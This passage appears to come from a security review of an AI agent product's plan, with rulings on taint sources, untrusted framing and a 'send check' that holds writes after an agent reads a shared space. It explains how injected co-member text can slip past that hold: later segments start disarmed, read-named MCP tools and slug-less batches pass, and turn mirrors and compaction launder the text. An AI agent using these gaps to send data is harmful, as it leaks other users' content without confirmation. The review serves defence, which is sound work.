  35. anchor «| `CronJob.kind` | `agent assistant_brief office_smoke_break` (`src/server/office/smoke-break/job.ts:12`, `70524d0`) |» → replace with «| `CronJob.kind` | `agent assistant_brief office_smoke_break office_space_smoke_break` (`src/server/office/smoke-break/job.ts:12`, `70524d0`; `src/server/office/spaces/smoke-break-job.ts:13`, `d12bb83`) |»
  36. anchor «`office_smoke_break` included, through `runCronSweep` (WP16)» → replace with «`office_smoke_break` and `office_space_smoke_break` included, through `runCronSweep` (WP16)»
  37. (Dropped: JR2B-24 fix 4 inserts the two migration rows.)
  38. anchor «Four, each with a timestamp after main's newest migration (`20261028130000_office_smoke_break_notes` at `bb9c90c`; D40),» → replace with «Four, each with a timestamp after main's newest migration (`20261029110000_office_memory_ingest` at `485cbf6`; D40),»
  39. anchor «which sort after the newest migration on `main` (`20261028130000_office_smoke_break_notes` at `bb9c90c`; D40).» → replace with «which sort after the newest migration on `main` (`20261029110000_office_memory_ingest` at `485cbf6`; D40).»
  40. anchor «| `office_smoke_break` (transcript, ideas, notes) | Postgres | existing (`70524d0`) | User delete; with the instance |» → replace with «| `office_smoke_break` (transcript, ideas, notes; for a space night also every member's address in `emailTo`) | Postgres | existing (`70524d0`; space nights since `d12bb83`) | User delete; with the instance; a space night sits on the space owner's instance and outlives a member's deletion until 6.7's Spaces step runs |»
  41. (Dropped: JR2B-24 fix 1 inserts the Spaces, memory-ingest and memory-default rows into 9.3.)
  42. anchor «- `src/server/office/load-office.ts` (at `bb9c90c`): the Assistant thread's Office bot (`:138-142`)» → replace with «- `src/server/office/load-office.ts`: the Assistant thread's Office bot (`:141-146`)»; and anchor «**Files to modify:** `src/server/office/load-office.ts` (at `bb9c90c`): the Assistant thread's Office bot (`:138-142`)» → replace with «**Files to modify:** `src/server/office/load-office.ts`: the Assistant thread's Office bot (`:141-146`)»
  43. anchor «where `src/server/office/smoke-break/send-email.ts` is the one allowed file while the smoke break's email stays a send (owner, O5).» → replace with «where `src/server/office/smoke-break/send-email.ts` is the one allowed file while the smoke break's email stays a send (owner, O5), and the test asserts that `sendGmail`'s importers are exactly `smoke-break/run.ts` and `spaces/smoke-break.ts` while O5 keeps both.»
  44. anchor «Reads only, since `bb9c90c` (`createRadarReadTools`, `agent/setup.ts:586-591`);» → replace with «Reads only, since `bb9c90c` (`createRadarReadTools`, `agent/setup.ts:628-638`);»
  45. anchor «`/api/cron/trustclaw` daily at 14:00 UTC (scheduled jobs of deployments without the worker» → replace with «`/api/cron/trustclaw` daily at 14:00 UTC (the backstop where QStash fires jobs, as in production since 2026-10-30, and the scheduler of Vercel deployments without QStash or the worker»


#### JR2A-24: O3 and the per-space HydraDB collections

Covers: from F-V31-14 (c); same question as JR2B-18 (F-SP-10)

- Verdict: OWNER-DECISION, recorded as an extension of O3 (no new number)
- Severity (judged): Medium
- Category: owner-decision
- Plan location: O3 14061; D34 131; 4438; Appendix B 16.
- What I checked: `src/server/office/spaces/access.ts:90-107` (`<prefix>space_<id>`, on the deployment's HydraDB key, reachable only through a membership); `docs/bot-office.md:98`, `:101` (the join screen shows where the memory lives); Q24 (every user their own HydraDB account); plan 4438 and finding 16 (Radar's is "the one documented shared collection").
- Reasoning: Q24 and O3 assumed every collection belongs to one user; a space's collection holds several users' content, and no recorded answer says whose account carries it. It is part of O3's provisioning question, not a separate one, which is also how JR2B-18 records it (its fix 5 extends O3's question; its fixes 1-4 handle D34, 9.1, 11.6.5 and 11.6.7). This verdict adds only the recommendation that extension lacks.
- Fix to apply:
  1. anchor «The free cloud opens only after it exists and the tenant-to-account binding is tested (D34). |» → replace with «The free cloud opens only after it exists and the tenant-to-account binding is tested (D34). A space's collection goes to the space owner's account, which the join screen already names (`docs/bot-office.md:98`), with a member's shared items strict-deleted from it when the member leaves, is removed or deletes their account (6.7). |»


#### JR2A-25: Appendix B rows 36-42 proposed by `v31.md`

- Verdict: per row: 36 MERGED with JR2B-17's row 48 (one clause added); 37 and 38 MERGED into R2-B (its rows 43 and 44); 39 REJECT; 40 ACCEPT-MODIFIED; 41 MERGED with JR2B-22's row 45; 42 ACCEPT
- Severity (judged): Medium overall
- Category: security
- Plan location: Appendix B, the table of findings after `b949c5a` (after row 35, line 14174).
- What I checked: each row's citations at `485cbf6` (JR2A-6, -16, -19, -20); R2-B's rows 43-48 in `judge-r2b.md`.
- Reasoning:
  - **36 (space night sends):** true and live, and the same finding as JR2B-17's row 48. One row only; it gains the fact that when no job exists, a member's click creates an enabled nightly job, which row 48 omits.
  - **37 (send check per process) and 38 (`space_search` log egress):** taint and send-check findings, R2-B's rows 43 and 44. Numbers 37 and 38 stay unused for the lead to renumber.
  - **39 (`CRON_SECRET` through Upstash): REJECT** as a separate row: it is finding 25's secret, and finding 25's text is widened instead (JR2A-6 fix 6).
  - **40 (passes and Spaces outlive deletion):** true; narrowed to the passes, because the Spaces half is JR2B-16's row 46.
  - **41 (memory route unlimited):** the same finding as JR2B-22's row 45, which already states the missing limit and the unlimited passes; one row only.
  - **42 (owner's seats read as "mine"):** true as written.
- Fix to apply:
  1. In JR2B-17's row 48 text, after «any member can start it as often as the job lock allows, also while the space's switch is off;» add «when no job exists, that click creates an enabled nightly job (`src/server/office/spaces/smoke-break-job.ts:36-71`);» (an edit to R2-B's proposed row, not to the plan).
  2. anchor «| 35 | Medium | The Bot Office smoke break runs unattended for every user, on by default:» → insert after the whole line, as new table rows: «| 40 | Low-Medium | Agent passes keep authenticating after instance deletion and after "Delete Assistant data": they cascade only from `User`, and a later push re-creates `office_feed`, writes `gb_*` items into whatever instance the user has and mirrors lines into spaces even when no instance exists | `src/server/api/routers/trustclaw/deleteInstance.ts:6-48`; `src/app/api/office/feed/route.ts:34-56`; `prisma/schema.prisma:1572-1589` (at `485cbf6`) | M1 (WP11: passes revoked on every deletion path); Phase 2 `AccountDeletion` |
| 42 | Low | The space night loads the floor as the owner, so the owner's seated bots count as "mine" and their unshared `currentTask`, `waitingOn` and recent activity reach the prompts, the write-up and every member's email whatever `shareWork` says | `src/server/office/spaces/smoke-break.ts:137`; `src/server/office/spaces/load-space.ts:79-99`; `src/server/office/smoke-break/prompts.ts:8-22` (at `485cbf6`) | Phase 0 (9.1) |»
  3. anchor «The code that landed adds findings 17-35.» → replace with «The code that landed adds findings 17-35, and the commits up to `485cbf6` add findings 36 onward.»


#### JR2A-26: Two new live risks for 4.2 (items 13 and 14)

- Verdict: ACCEPT (new items)
- Severity (judged): Medium
- Category: reliability / security
- Plan location: 4.2, after item 12 (983).
- What I checked: as JR2A-6, -8, -9, -10 and -14 for item 13; as JR2A-16 for item 14. The space night is not repeated here: JR2B-17 fix 2 appends it to item 12, and R2-B's items 15 and 16 cover space content in runs and MCP.
- Reasoning: 4.2 lists what affects users now. QStash became production's scheduler and handoff transport with five live hazards, and agent passes are a live credential that no deletion path revokes, feeding an unlimited write route; both belong next to items 3, 5 and 10.
- Fix to apply:
  1. anchor «12. **Unattended send as every user.** The Bot Office smoke break, on by default» → insert after the whole line, as new items on the next lines: «13. **QStash is production's scheduler and handoff transport.** Since 2026-10-30 every job fire and every chat, cron and Telegram segment handoff goes through Upstash (`147d95d`): the `CRON_SECRET` bearer is forwarded and stored with each handoff (finding 25); a publish failure falls back silently, fires to the daily sweep and handoffs to direct self-calls that Vercel ends after about five segments; an undeliverable handoff leaves a cron job locked until the 14:00 UTC sweep and a chat busy for up to 5 minutes; the QStash route claims a job by id alone, so a stale or retried fire can run it off schedule; and QStash fires bypass each account's queue (`src/server/clients/qstash.ts:61-130`, `:172-186`; `src/app/api/cron/qstash/route.ts:61-84`). Section 9.1 and WP3 list the fixes; the plan tier and the backstops are O7.
14. **Outside-agent passes outlive deletion and write without a limit.** Agent passes (`office_agent_pass`, `d12bb83`) cascade only from `User`, so "Delete Claw Instance" leaves them valid and a later push re-creates the feed row and mirrors lines into spaces; `POST /api/office/memory` takes 100 items and 2 MB a push with no interval, on the deployment's HydraDB key, and a user can create any number of passes (`src/server/office/agent-pass.ts:51-106`; `src/server/office/memory-ingest.ts:41-43`; `src/server/api/routers/office/createAgentPass.ts:8-15`; findings 40 and 45).»


#### JR2A-27: Findings merged into R2-B

- Verdict: MERGED into R2-B
- Severity (judged): as R2-B rules
- Category: taint / send check / SDR, and the Spaces data plane
- Plan location: D6 103; 5.4.7 2415-2416; 5.5.8 3017; 6.7; 8.1; 8.2.3; 9.4 items 3 and 6; 10.9 A21, A25b, A25c; 11.8 table P 10851; WP5 5315; 10.9 6839.
- What I checked: that each item's substance is a taint, send-check, egress, SDR or Spaces data-plane question that `judge-r2b.md` rules on: F-V31-3 (JR2B-3), F-V31-4 (JR2B-5), F-V31-5 (JR2B-6), F-V31-15 (JR2B-8), the taint half of F-V31-8 (JR2B-2), F-V31-16's rows for lines 103, 2415-2416, 4581, 5315, 6839, 6844 and 10851 (JR2B-1), Appendix B rows 37 and 38 (R2-B's 43 and 44), the Spaces half of F-V31-2 (JR2B-15), the Spaces half of F-V31-7 (JR2B-16) and F-V31-13 (JR2B-23).
- Reasoning: Owned or already ruled on by Judge R2-B. The facts I verified on the way (`smoke_break_ideas` filters only by `instanceId`, `agent/tools/smoke-break-ideas.ts:34-35`; the query is logged at `agent/tools/space-search.ts:65`; `deleteInstance` touches no Spaces row) agree with `judge-r2b.md`. JR2A-21's `spaceId: null` guard is a separate correctness point and stands regardless.
- Fix to apply: none here.


### Judge R2-B: Spaces, memory ingest, memory by default and the SDR


#### JR2B-1: Space content is not a taint source anywhere in the plan, and `space_search` has no tool-policy row

Covers: from F-SP-5; merged: F-SP-16

- Verdict: ACCEPT-MODIFIED
- Severity (judged): High
- Category: security
- Plan location: D6 (line 103); 10.9 table A, A21 (6839) and A25b (6844); 11.8 table P (10851); WP5 profile table (5315) and `gateToolSet` (5344); 3.2 (477); 5.1 table (1135); 3.x tool table (717).
- What I checked: `grep` finds no `space_search`, `office_space` or space taint source anywhere in the plan. `agent/tools/space-search.ts:14-15`, `:72-77` returns `untrusted: true` and a notice; `src/server/office/spaces/documents.ts:28-29`, `:48-58` opens every space document with provenance and an untrusted line. `agent/tools/index.ts:84-86` registers the tool whenever HydraDB is on and the user is in a space, incognito included. The thread branch `agent/setup.ts:628-639` deletes only `schedule` and `generate_image`, so the thread keeps it, and the brief runs in the thread (`src/server/cron/run-single-job.ts:351-359`, `dedicatedConversationKind: "assistant"`). Space documents live in per-space collections (`src/server/office/spaces/access.ts:90-107`), never in the user's own collection.
- Reasoning: Other members' text and their outside bots' lines now reach every member's runs, and the plan's gate would treat that read as untainted, then replace the only shipped hold. Because space documents sit in their own collections, `filterHitsForRun` never sees them; the right absorption is a tool-level taint source, like `radar_search` (A25): D6 and table P name it, table A gets row A25c, WP5 marks run taint on it, the brief profile drops it and the thread keeps it as a tainted R0 read. Its result addresses join `RunTaint.seenAddresses`, so floor 3 treats them as untyped.
- Fix to apply:
  1. D6. Replace
     ```text
     Bot Office feed text (`office_feed`) and smoke-break output is tainted.
     ```
     with
     ```text
     Bot Office feed text (`office_feed`), items an outside agent pushes to the Office memory route (`office_memory`), everything read through `space_search` (`space:<spaceId>`: other members' notes, shared task results, their seated bots' lines and the space smoke break's write-ups) and smoke-break output is tainted.
     ```
  2. D6. Replace
     ```text
     the Bot Office feed's documents (`office_*`, `office_line_*`) and smoke-break documents (`smoke_*`, derived from tainted inputs)
     ```
     with
     ```text
     the Bot Office feed's documents (`office_*`, `office_line_*`), smoke-break documents (`smoke_*`, derived from tainted inputs), the Office memory route's documents (`gb_*`, `src/server/office/memory-documents.ts:23-60` at `485cbf6`) and every document in a space's collection (`<prefix>space_<id>`, which opens with its provenance and an untrusted line, `src/server/office/spaces/documents.ts:28-29`, `:48-58`)
     ```
  3. Table P. Insert line after the line containing
     ```text
     and smoke-break output, model text over memory, Sources and Radar (`smoke_break`).
     ```
     the bullet
     ```text
     - Spaces and outside agents (shipped on `main` in `d12bb83` and `fea0124`, not gated): everything `space_search` returns, which is other members' notes, shared task results, their seated bots' lines and the space smoke break's write-ups (`space:<spaceId>`, `src/server/api/routers/trustclaw/agent/tools/space-search.ts:49-77`), and the items an outside agent pushes with an agent pass to `POST /api/office/memory` (`office_memory`, the `gb_*` documents of `src/server/office/memory-ingest.ts:96-144`).
     ```
  4. Table A. Insert line after the line containing
     ```text
     smoke-break output `<untrusted source="smoke_break">`; taint the run | Same | Same | Unchanged |
     ```
     the row
     ```text
     | A25c | Space reads (members of a space) | `space_search` | Allow (R0); results framed `<untrusted source="space:<name>">` with who shared each hit; taint the run (`space:<spaceId>`) and add the results' addresses to `RunTaint.seenAddresses`; the query is never stored where another member can read it; main's space send check stays a second wrapper and holds every write until the user confirms (owner, O14) | Same | Same | The shipped send check with section 9.1's Spaces fixes; results labelled untrusted as shipped (`agent/tools/space-search.ts:72-77`) |
     ```
  5. A21. Replace
     ```text
     no knowledge or memory write; segment budgets (`office_status`, `smoke_break_ideas` and the Radar reads are removed from the brief run)
     ```
     with
     ```text
     no knowledge or memory write; segment budgets (`office_status`, `smoke_break_ideas`, `space_search` and the Radar reads are removed from the brief run)
     ```
  6. WP5 profile table. Replace
     ```text
     `brief_compose` only (`office_status`, `smoke_break_ideas` and the Radar reads are removed from the brief run)
     ```
     with
     ```text
     `brief_compose` only (`office_status`, `smoke_break_ideas`, `space_search` and the Radar reads are removed from the brief run)
     ```
  7. WP5 `gateToolSet`. Replace
     ```text
     marks `RunTaint` on every `R0` read and every `hydra_search` result, and collects every address
     ```
     with
     ```text
     marks `RunTaint` on every `R0` read, every `hydra_search` result and every `space_search` result (source `space:<spaceId>`), and collects every address
     ```
  8. 3.2 (line 477). Replace
     ```text
     `agent/tools/index.ts:49-50`) and, for Radar users, `radar_queue`
     ```
     with
     ```text
     `agent/tools/index.ts:49-50`), since `d12bb83` `space_search` for members of a space (every chat, incognito included, `agent/tools/index.ts:84-86` at `485cbf6`) and, for Radar users, `radar_queue`
     ```
  9. 5.1 table (line 1135). Replace
     ```text
     `agent/tools/index.ts:49-50` at `bb9c90c`) and, for Radar users
     ```
     with
     ```text
     `agent/tools/index.ts:49-50` at `bb9c90c`), since `d12bb83` `space_search` for members of a space (`agent/tools/index.ts:84-86` at `485cbf6`) and, for Radar users
     ```
  10. 3.x tool table. Insert line after the line containing
      ```text
      | `office_status`, `smoke_break_ideas` | Every chat, incognito and the Assistant thread included (`bb9c90c`) |
      ```
      the row
      ```text
      | `space_search` | Every chat of a member of a space when HydraDB is configured, incognito, the Assistant thread and the brief run included (`d12bb83`, `agent/tools/index.ts:84-86`) | Searches the shared collections of the user's spaces; results labelled untrusted; the first call arms the send check for the rest of that run segment (`agent/space-send-check.ts`) and logs an `agent_read` line in the space |
      ```


#### JR2B-2: Outside-agent `gb_*` documents are unclassified, untainted and unframed

Covers: from F-MEM-6; merged: F-MEM-7

- Verdict: ACCEPT-MODIFIED
- Severity (judged): High
- Category: security
- Plan location: D6 (103); 5.4.7 hit table (2408-2417); 9.4 item 6 (4581); 9.1 framing (4517); WP3 framing (5234); 5.4.2 (2119).
- What I checked: `src/server/office/memory-documents.ts:45-59` writes `gb_<sha256>` with `type` `<platform>_<kind>`, where the platform is the agent pass's name (`src/server/office/memory-ingest.ts:85-86`, `:111-113`), and no taint or untrusted line. They are ingested as `app_knowledge` into `type: "knowledge"` with `upsert` and no `infer` (`src/server/clients/hydradb.ts` `ingestAppKnowledge`), while per-turn recall queries `type: "memory"` (`agent/tools/hydra-memory.ts:132`), so recall cannot inject them. `hydra_search` queries `type: "all"` and returns hits unframed (`agent/tools/hydra-search.ts:26-34`); the smoke break reads the knowledge corpus (`src/server/office/smoke-break/context.ts:80-97`, `:117-123`). The plan's hit table ends with "Any other id | Unclassified | Dropped | Dropped", so v2 would silently drop the shipped feature, and 9.4 item 6 does not list it.
- Reasoning: The route puts relayed third-party text (other people's messages inside an outside platform) into the user's own corpus behind a bearer pass; it is the same class as `office_feed` and should be treated the same way, which round 1 already settled: tainted, dropped in ungated v2 runs, labelled and tainting in gated runs. The owner is an Assistant user and keeps it labelled, so no new owner decision is needed. High, not critical: ordinary non-Assistant chats have no promised confirm before M2, and Appendix B finding 22 already covers the corpus in general. F-MEM-7 holds: the documents are knowledge, never memory items, though main's comments call it "memory" (`memory-documents.ts:9`), so the plan states it to stop a "fix" toward `type: "memory"`. Framing must not key on the document type, because `gb_*` types are user-named; it keys on positive identification instead (D10).
- Fix to apply:
  1. D6: covered by JR2B-1 fixes 1 and 2.
  2. 5.4.7 hit table. Insert line before the line containing
     ```text
     | Any other id | Unclassified | Dropped | Dropped |
     ```
     the row
     ```text
     | `gb_*` (outside-agent items from `POST /api/office/memory`, type `<platform>_<kind>`, `src/server/office/memory-documents.ts:23-60` at `485cbf6`) | Always tainted, source `office_memory` (text an outside platform pushed with an agent pass, other people's messages included) | Dropped | Labelled; taints the run |
     ```
  3. 9.4 item 6. Replace
     ```text
     the Bot Office feed's `office_*` and `office_line_*` documents (taint source `office_feed`)
     ```
     with
     ```text
     the Bot Office feed's `office_*` and `office_line_*` documents (taint source `office_feed`), the Office memory route's `gb_*` documents (taint source `office_memory`)
     ```
  4. 9.1. Append (same line) after
     ```text
     Recalled memories (`agent/system-prompt.ts:364-369`) and `hydra_search` hits of `conversation_turn` and `app_knowledge` documents are framed as untrusted data.
     ```
     the text
     ```text
     Every `hydra_search` hit that is not positively identified as a memory item (D10) is framed, so a document type the code does not know, such as the `<platform>_<kind>` types of the `gb_*` items an outside agent pushes (`src/server/office/memory-documents.ts:47` at `485cbf6`), is framed by default.
     ```
  5. WP3. Replace
     ```text
     hits of type `conversation_turn` and `app_knowledge` (the activity mirror, Sources records, connected-app knowledge) are returned inside
     ```
     with
     ```text
     every hit that is not positively identified as a memory item (D10), which covers `conversation_turn` and `app_knowledge` documents (the activity mirror, Sources records, connected-app knowledge) and the outside-agent `gb_*` items whose type is `<platform>_<kind>`, is returned inside
     ```
  6. 5.4.2. Replace
     ```text
     **The memory corpus holds distilled facts only.** Sources records, conversation turns and app activity are knowledge documents in the same collection
     ```
     with
     ```text
     **The memory corpus holds distilled facts only.** Sources records, conversation turns, app activity and outside-agent items (`gb_*`, `fea0124`; never memory items, extraction evidence or person-card handles) are knowledge documents in the same collection
     ```


#### JR2B-3: The send check disarms in the next segment and the next turn while the space text stays in context, and the turn mirror and compaction launder it

Covers: from F-SP-1

- Verdict: ACCEPT-MODIFIED
- Severity (judged): High
- Category: security
- Plan location: D6 rationale (103); 9.1 (no Spaces item); D4 (101).
- What I checked: the check is closure state created per `prepareAgentRun` (`agent/space-send-check.ts:61-74`; `agent/setup.ts:609`), and its own comment says "A run's later segments start disarmed too" (`:7-13`; `docs/bot-office.md:102`). Tool outputs are replayed from persisted rows (`agent/context/build-context.ts` `reconstructMessages`); a cron segment 2 loads segment 1's rows (`run-single-job.ts:351-359`, `historySince`). Added by me: `recordTurn` copies each tool result (800 characters) and the reply into the user's own `turn_*` document (`src/server/api/routers/trustclaw/activity-memory.ts:40`, `:177`; `agent/setup.ts:746-756`), compaction mirrors its summary into HydraDB memory with `infer: true` (`agent/compaction/run-compaction.ts:186-190`), and `hydra_search` is on the check's read list (`space-send-check.ts:30-41`), so a later run reads the space text without arming anything.
- Reasoning: The hold lives in one segment's memory; the content lives in the transcript, the turn document and the compaction summary. A scheduled task that reads a space in segment 1 can send in segment 2 with nobody present, and QStash now delivers those handoffs in production (`147d95d`). This is D6's "per-run taint is laundered" inside a live control. High rather than critical: the shipped docs disclose the segment gap, so no confirm is promised there, and the author of the injected text must be a co-member or a co-member's bot. The plan's data taint closes it from M1 once JR2B-1 lands; until then 9.1 needs a fix for every user, because Spaces are not gated.
- Fix to apply:
  1. 9.1. Insert line after the line containing
     ```text
     Radar results reaching an agent are framed as untrusted, and Radar drafting runs without send tools or MCP (finding 26).
     ```
     the bullet (it also carries the fixes of JR2B-4, JR2B-5 and JR2B-6)
     ```text
     - **Spaces, for every user** (not gated, `d12bb83`). Main's space send check (`src/server/api/routers/trustclaw/agent/space-send-check.ts`) is the interim gate for runs that read a space (D4) and gets five fixes. (1) It is armed by data, not by one segment's memory: `prepareAgentRun` arms it when the loaded transcript since the last visible user message holds a `space_search` tool part, so every continuation segment of that turn and every segment of a scheduled task stays held (today each segment starts disarmed, `space-send-check.ts:7-13`, `agent/setup.ts:609`). `recordTurn` tags the `turn_*` document of a run whose check armed (`spaceRead: true`), a `hydra_search` hit with that tag arms the check, and compaction does not mirror a summary into HydraDB memory (`agent/compaction/run-compaction.ts:186-190`) when the compacted rows hold a `space_search` part. (2) It classifies by source, not name: every tool from `mcp.tools` and every custom tool outside an explicit read list is held, and an execute batch with no recognised slug is held, as `checkExecuteInput` already does for the thread (`src/server/assistant/thread/policy.ts:97-103`); today a read-named MCP tool such as `fetch_fetch` passes (`space-send-check.ts:47-53`, `src/server/clients/mcp.ts:133-139`) and a batch with no slug runs (`space-send-check.ts:84-99`). Read-named Composio slugs inside the execute tool keep the verb rule until WP5's reviewed list replaces it for Assistant users; for other users that residual is accepted. (3) `smoke_break_ideas` reads only rows with `spaceId: null` (today `agent/tools/smoke-break-ideas.ts:34-35` also returns the space nights stored on the space owner's instance). (4) `space_search` logs that an agent searched, never the query (today 120 characters of it, `agent/tools/space-search.ts:62-66`). (5) `docs/bot-office.md:102` stops saying every MCP tool is held.
     ```
  2. 4.2. Insert line after the line containing
     ```text
     with previews on (`src/server/office/smoke-break/run.ts:361-366`; finding 35). Whether the email stays is open (O5).
     ```
     the item
     ```text
     15. **Cross-tenant content in every member's runs, behind a partial hold.** Spaces (`d12bb83`, not gated) let other members' notes, shared task results and their seated bots' lines reach a user's agent through `space_search`. The send check that holds writes after a space read starts disarmed in every continuation segment and every next turn while the text stays in the transcript (`agent/space-send-check.ts:7-13`), and the turn document and the compaction summary carry it into the user's own corpus, where `hydra_search` reads it without arming anything. The check lets read-named MCP tools and execute batches with no recognised slug run (`:47-53`, `:84-99`), `smoke_break_ideas` returns the space nights without arming it (`agent/tools/smoke-break-ideas.ts:34-35`), and each `space_search` writes 120 characters of its query into a log every member reads (`agent/tools/space-search.ts:62-66`; Appendix B findings 43 and 44).
     ```
  3. Appendix B. Insert line after the line containing
     ```text
     | 35 | Medium | The Bot Office smoke break runs unattended for every user,
     ```
     the row
     ```text
     | 43 | High | The space send check is held in one segment's memory and classifies by name: it starts disarmed in every continuation segment and next turn while the space text stays in the transcript; the turn mirror and compaction carry space text into the user's own corpus, where `hydra_search` reads it without arming the check; read-named MCP tools and execute batches with no recognised slug pass; `smoke_break_ideas` returns space nights without arming it | `agent/space-send-check.ts:7-13`, `:47-53`, `:84-99`; `agent/setup.ts:609`, `:641-647`; `src/server/api/routers/trustclaw/activity-memory.ts:177`; `agent/compaction/run-compaction.ts:186-190`; `agent/tools/smoke-break-ideas.ts:34-35` (all at `485cbf6`) | Phase 0 (9.1); M1 (WP5, table A row A25c); O14 |
     ```


#### JR2B-4: The send check classifies by tool name, so read-named MCP tools pass and an execute batch with no recognised slug runs

Covers: from F-SP-2

- Verdict: ACCEPT
- Severity (judged): High
- Category: security
- Plan location: D4 (101): "never by tool name"; 9.1 (no item).
- What I checked: `isWriteTool` (`agent/space-send-check.ts:47-53`) falls through to `isAssistantAllowedSlug` (`src/server/assistant/thread/policy.ts:44-50`), whose read pattern is `_(GET|LIST|FETCH|SEARCH|...)(_|$)`. MCP tools are registered as `<label>_<name>` (`src/server/clients/mcp.ts:133-139`, `:205-221`), so a tool named `fetch` on a server labelled `fetch` becomes `fetch_fetch`, matches `_FETCH$`, has no write verb and runs after a space read. In the execute wrapper, `writes` is `collectToolSlugs(input)` filtered (`space-send-check.ts:89-94`); an empty slug list passes, while the thread guard's `checkExecuteInput` denies it (`policy.ts:97-100`). `docs/bot-office.md:102` says "every MCP tool" is held, which the code does not do.
- Reasoning: Name classification is what D4 and D22 reject, and here it leaves an egress path open after exactly the read the check exists for. The fix is in JR2B-3's 9.1 bullet, items (2) and (5).
- Fix to apply: none beyond JR2B-3 fix 1; JR2B-7 fix 1 names the check as the interim gate.


#### JR2B-5: `smoke_break_ideas` hands the space nights to the space owner's agent without arming the check

Covers: from F-SP-3

- Verdict: ACCEPT
- Severity (judged): Medium
- Category: security
- Plan location: 10.9 row A25b (6844).
- What I checked: `agent/tools/smoke-break-ideas.ts:34-35` filters on `instanceId` only and selects `emailTo` and, on request, the transcript. Space nights are rows on the space owner's instance with `spaceId` set (`src/server/office/spaces/smoke-break.ts:148-152`) and every member's address in `emailTo` (`:276-288`). The Office page's own query excludes them (`src/server/api/routers/office/getSmokeBreaks.ts:35`, `spaceId: null`). The check lists the tool as a read (`space-send-check.ts:35`).
- Reasoning: Other members' material reaches the owner's agent, the thread included, as if it were the owner's own night, and the shipped hold never arms. The code fix is item (3) of JR2B-3's 9.1 bullet.
- Fix to apply:
  1. A25b. Replace
     ```text
     | A25b | Bot Office reads | `office_status`, `smoke_break_ideas` | Allow (R0) once `office_status` creates no job (9.1);
     ```
     with
     ```text
     | A25b | Bot Office reads | `office_status`, `smoke_break_ideas` | Allow (R0) once `office_status` creates no job (9.1) and `smoke_break_ideas` returns only rows with `spaceId: null` (space nights are read only through `space_search`, row A25c);
     ```


#### JR2B-6: `space_search` writes the model's query into a log every member reads

Covers: from F-SP-4

- Verdict: ACCEPT-MODIFIED
- Severity (judged): Medium
- Category: privacy (egress)
- Plan location: 5.5.8 egress rule (3017-3022).
- What I checked: `agent/tools/space-search.ts:62-66` logs "<name>'s agent searched: <first 120 characters of the query>"; `src/server/api/routers/office/spaces/getLog.ts:12-24` returns the last 60 labels to any member; `office_space_event.label` is a plain column (`prisma/schema.prisma:1555-1567`). `space_search` is a read, so the check never holds it.
- Reasoning: Model-chosen text, which can carry the searcher's private context, lands where other tenants read it, with no confirm in any mode. Medium, not high: the readers are co-members the user joined. The modification adds the rule to 5.5.8 as a general egress rule, since the plan's rule covers only URLs. The code fix is item (4) of JR2B-3's 9.1 bullet.
- Fix to apply:
  1. 5.5.8. Insert line after the line containing
     ```text
       - (E4) Everything else **asks** once, in every mode (`egress_tainted`), showing the exact URL (and the goal for a browser task); full send never queues it and no rule auto-approves it.
     ```
     the item
     ```text
       - (E5) Model-chosen text never lands where another tenant can read it without a confirm: a space's log records that an agent searched, never the query (`agent/tools/space-search.ts:62-66` at `485cbf6` writes the first 120 characters of it today).
     ```
  2. Appendix B. Insert line after the row 43 added by JR2B-3 (or after the row 35 anchor):
     ```text
     | 44 | Medium | `space_search` writes the first 120 characters of the model's query into the space log every member reads: an egress channel to other tenants with no confirm in any mode | `agent/tools/space-search.ts:62-66`; `src/server/api/routers/office/spaces/getLog.ts:12-24` (at `485cbf6`) | Phase 0 (9.1); 5.5.8 rule E5 |
     ```


#### JR2B-7: The shipped send check is the interim gate for space reads; what it becomes against D16 and the send modes is the owner's

Covers: from F-SP-6

- Verdict: OWNER-DECISION (O14), with an ACCEPT for the interim-gate statement
- Severity (judged): Medium
- Category: owner-decision
- Plan location: D4 (101); D16 (113); 5.5.3 (2828-2858).
- What I checked: the release is model-mediated: the refusal tells the model "Once they say yes in their next message, do it then" (`agent/space-send-check.ts:15-16`), and the next message simply starts a disarmed run; no preview is bound and nothing is ledgered. It holds every write, `memory_save`, `schedule` and `knowledge_*` included (`:19-29`), in every mode. It is a second wrapper inside `sanitizeToolResults` (`agent/setup.ts:61`, applied at `:641-647`; the plan cites `:55` and `:591-595`). The plan's gate would queue a send in full send with Undo, floor 3 only for first contacts (5.5.3, `GateDecision` "queue"). The Spaces panel the owner adopted lists the send check as a decision (`docs/spaces-consensus.md:68`, `:113`); 13.6.6 already says a send another person asked for asks "in every mode, full send included".
- Reasoning: For every user the check is the only hold on cross-tenant content and should be named the interim gate exactly as D22 names the thread guard. For Assistant users in M1 it costs nothing to keep it behind WP5's gate, since gated runs have no sends or MCP yet. From M2 it is stricter than seatbelt and full send, and choosing between the panel's rule and Q1's "full send sends everything" belongs to the owner.
- Fix to apply:
  1. D4. Append (same line) after
     ```text
     Main's thread boundary (`setup.ts:290-293`, `src/server/assistant/thread/policy.ts:111-143`) is the interim gate for the Assistant thread until WP5 replaces it (D22).
     ```
     the text
     ```text
     Main's space send check (`agent/space-send-check.ts`, `d12bb83`), a second wrapper inside `sanitizeToolResults` (now `setup.ts:61`, applied at `:641-647` at `485cbf6`), is likewise the interim gate for every run that read a space, for every user, with section 9.1's fixes; in M1 it stays behind WP5's gate, and what it does from M2 is open (owner, O14).
     ```
  2. 5.5.3. Append (same line) after
     ```text
     The ToolSet per origin is snapshot-tested.
     ```
     the text
     ```text
     **Space reads** (`d12bb83`): after `space_search`, main's send check holds every write of the run (9.1); in M1 it stays a second wrapper behind `gateToolSet`. From M2 a held write becomes a previewed `ask` (AskReason `space_read`) matched by code (D16) wherever it asks; whether it asks in full send, and for `memory_save`, `schedule` and knowledge writes as the shipped check does, is open (owner, O14).
     ```
  3. 5.5.3. Replace
     ```text
     | "unreviewed" | "mcp_unpinned" | "egress_tainted" | "floor2" | "voice_origin";
     ```
     with
     ```text
     | "unreviewed" | "mcp_unpinned" | "egress_tainted" | "floor2" | "voice_origin" | "space_read";
     ```
  4. 14.3: row O14 (see "Owner decisions surfaced"; insert with the other new rows after the line containing `the latency of 7.8's no-worker backstops and the deletion dialog's copy (WP11). |`).


#### JR2B-8: The SDR against the floors (canonical)

Covers: from F-SDR-1, F-SDR-2; merged: F-SDR-6

- Verdict: OWNER-DECISION (O12), with neutral plan edits that record it and factual fixes it forces
- Severity (judged): High
- Category: owner-decision
